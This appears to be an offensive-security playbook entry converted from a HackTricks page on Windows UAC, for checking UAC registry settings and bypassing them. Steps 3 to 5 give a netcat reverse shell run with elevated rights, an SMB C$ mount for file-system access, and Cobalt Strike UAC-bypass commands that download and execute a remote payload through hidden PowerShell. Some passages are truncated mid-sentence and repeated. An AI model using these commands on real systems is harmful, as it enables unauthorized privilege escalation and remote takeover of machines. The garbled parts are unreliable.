---
id: challenge-uac-user-account-control-ff33f7
name: UAC - User Account Control
description: If EnableLUA=0 or doesn't exist, no UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=1 , No UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=0, No UAC for RID 500 (Built-in Administrator) If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=1, UAC for everyone All this information can be gathered using the metasploit module: post/windows/gather/win_privs You can also check the groups of your user and get the integrity level:
category: forensics
triggers: [uac - user account control, registry_analysis, unknown, uac, user, account, control]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-74d955b70ce8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# UAC - User Account Control

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-74d955b70ce8.json` (`TECH-444A4E7A13373DA3`)
**Source validation:** `imported`

## When to use

- UAC - User Account Control
- registry_analysis
- Unknown

## Steps

### 1. Check UAC

To confirm if UAC is enabled do: If it's 1 then UAC is activated, if its 0 or it doesn't exist, then UAC is inactive. Then, check which level is configured: If 0 then, UAC won't prompt (like disabled) If 1 the admin is asked for username and password to execute the binary with high rights (on Secure Desktop) If 2 (Always notify me) UAC will always ask for confirmation to the administrator when he tries to execute something with high privileges (on Secure Desktop) If 3 like 1 but not necessary on Documented artifact: REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System EnableLUA REG_DWORD 0x1

### 2. Check UAC (command 2)

To confirm if UAC is enabled do: If it's 1 then UAC is activated, if its 0 or it doesn't exist, then UAC is inactive. Then, check which level is configured: If 0 then, UAC won't prompt (like disabled) If 1 the admin is asked for username and password to execute the binary with high rights (on Secure Desktop) If 2 (Always notify me) UAC will always ask for confirmation to the administrator when he tries to execute something with high privileges (on Secure Desktop) If 3 like 1 but not necessary on Documented artifact: REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System ConsentPromptBehaviorAdmin REG_DWORD 0x5

### 3. UAC disabled

If UAC is already disabled (ConsentPromptBehaviorAdmin is 0) you can execute a reverse shell with admin privileges (high integrity level) using something like:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell {target_ip} 4444"
```

### 4. **Very** Basic UAC "bypass" (full file system access)

If you have a shell with a user that is inside the Administrators group you can mount the C$ shared via SMB (file system) local in a new disk and you will have access to everything inside the file system (even Administrator home folder). {% hint style="warning" %} Looks like this trick isn't working anymore {% endhint %}

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### 5. UAC bypass with cobalt strike

The Cobalt Strike techniques will only work if UAC is not set at it's max security level Empire and Metasploit also have several modules to bypass the UAC.

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/b'))"
```

### 6. UAC bypass exploits

UACME which is a compilation of several UAC bypass exploits. Note that you will need to compile UACME using visual studio or msbuild. The compilation will create several executables (like Source\Akagi\outout\x64\Debug\Akagi.exe) , you will need to know which one you need.\ You should be careful because some bypasses will prompt some other programs that will alert the user that something is happening. UACME has the build version from which each technique started working. You can search for a tech Documented artifact: PS C:\> [environment]::OSVersion.Version Major Minor Build Revision ----- ----- ----- -------- 10 0 14393 0

## Placeholders to review

`UAC`, `IEX`, `CMSTPLUA`, `COM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
